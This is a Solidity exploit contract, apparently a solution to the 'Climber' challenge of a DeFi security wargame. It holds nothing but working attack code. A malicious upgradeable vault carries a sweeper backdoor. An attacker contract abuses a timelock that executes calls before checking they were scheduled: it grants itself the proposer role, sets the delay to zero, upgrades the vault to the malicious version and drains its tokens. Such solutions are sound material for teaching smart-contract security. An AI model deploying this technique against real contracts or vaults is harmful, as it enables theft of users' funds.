// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

import {ClimberTimelock} from "../../src/climber/ClimberTimelock.sol";
import {ClimberVault} from "../../src/climber/ClimberVault.sol";
import {OwnableUpgradeable} from "@openzeppelin/contracts-upgradeable/access/OwnableUpgradeable.sol";
import {Initializable} from "@openzeppelin/contracts-upgradeable/proxy/utils/Initializable.sol";
import {UUPSUpgradeable} from "@openzeppelin/contracts-upgradeable/proxy/utils/UUPSUpgradeable.sol";
import {IERC20} from "@openzeppelin/contracts/token/ERC20/IERC20.sol";

contract MaliciousVault is Initializable, OwnableUpgradeable, UUPSUpgradeable {
    uint256 private _lastWithdrawalTimestamp;
    address private _sweeper;

    function initialize(address) external initializer {
        __Ownable_init(msg.sender);
        __UUPSUpgradeable_init();
    }

    function _authorizeUpgrade(address) internal override onlyOwner {}

    function setSweeper(address newSweeper) external onlyOwner {
        _sweeper = newSweeper;
    }

    function sweepFunds(address token) external {
        require(msg.sender == _sweeper, "not sweeper");
        IERC20(token).transfer(_sweeper, IERC20(token).balanceOf(address(this)));
    }
}

contract ClimberAttacker {
    ClimberTimelock timelock;
    ClimberVault vault;
    address token;
    address recovery;
    address[] targets;
    uint256[] values;
    bytes[] dataElements;

    constructor(ClimberTimelock _timelock, ClimberVault _vault, address _token, address _recovery) {
        timelock = _timelock;
        vault = _vault;
        token = _token;
        recovery = _recovery;

        targets = new address[](4);
        values = new uint256[](4);
        dataElements = new bytes[](4);

        targets[0] = address(timelock);
        dataElements[0] = abi.encodeWithSignature(
            "grantRole(bytes32,address)", keccak256("PROPOSER_ROLE"), address(this)
        );

        targets[1] = address(timelock);
        dataElements[1] = abi.encodeWithSignature("updateDelay(uint64)", uint64(0));

        MaliciousVault malicious = new MaliciousVault();
        targets[2] = address(vault);
        dataElements[2] = abi.encodeWithSignature(
            "upgradeToAndCall(address,bytes)",
            address(malicious),
            abi.encodeWithSignature("setSweeper(address)", address(this))
        );

        targets[3] = address(this);
        dataElements[3] = abi.encodeWithSignature("timelockSchedule()");
    }

    function attack() external {
        timelock.execute(targets, values, dataElements, bytes32(0));
        MaliciousVault(address(vault)).sweepFunds(token);
        IERC20(token).transfer(recovery, IERC20(token).balanceOf(address(this)));
    }

    function timelockSchedule() external {
        timelock.schedule(targets, values, dataElements, bytes32(0));
    }
}
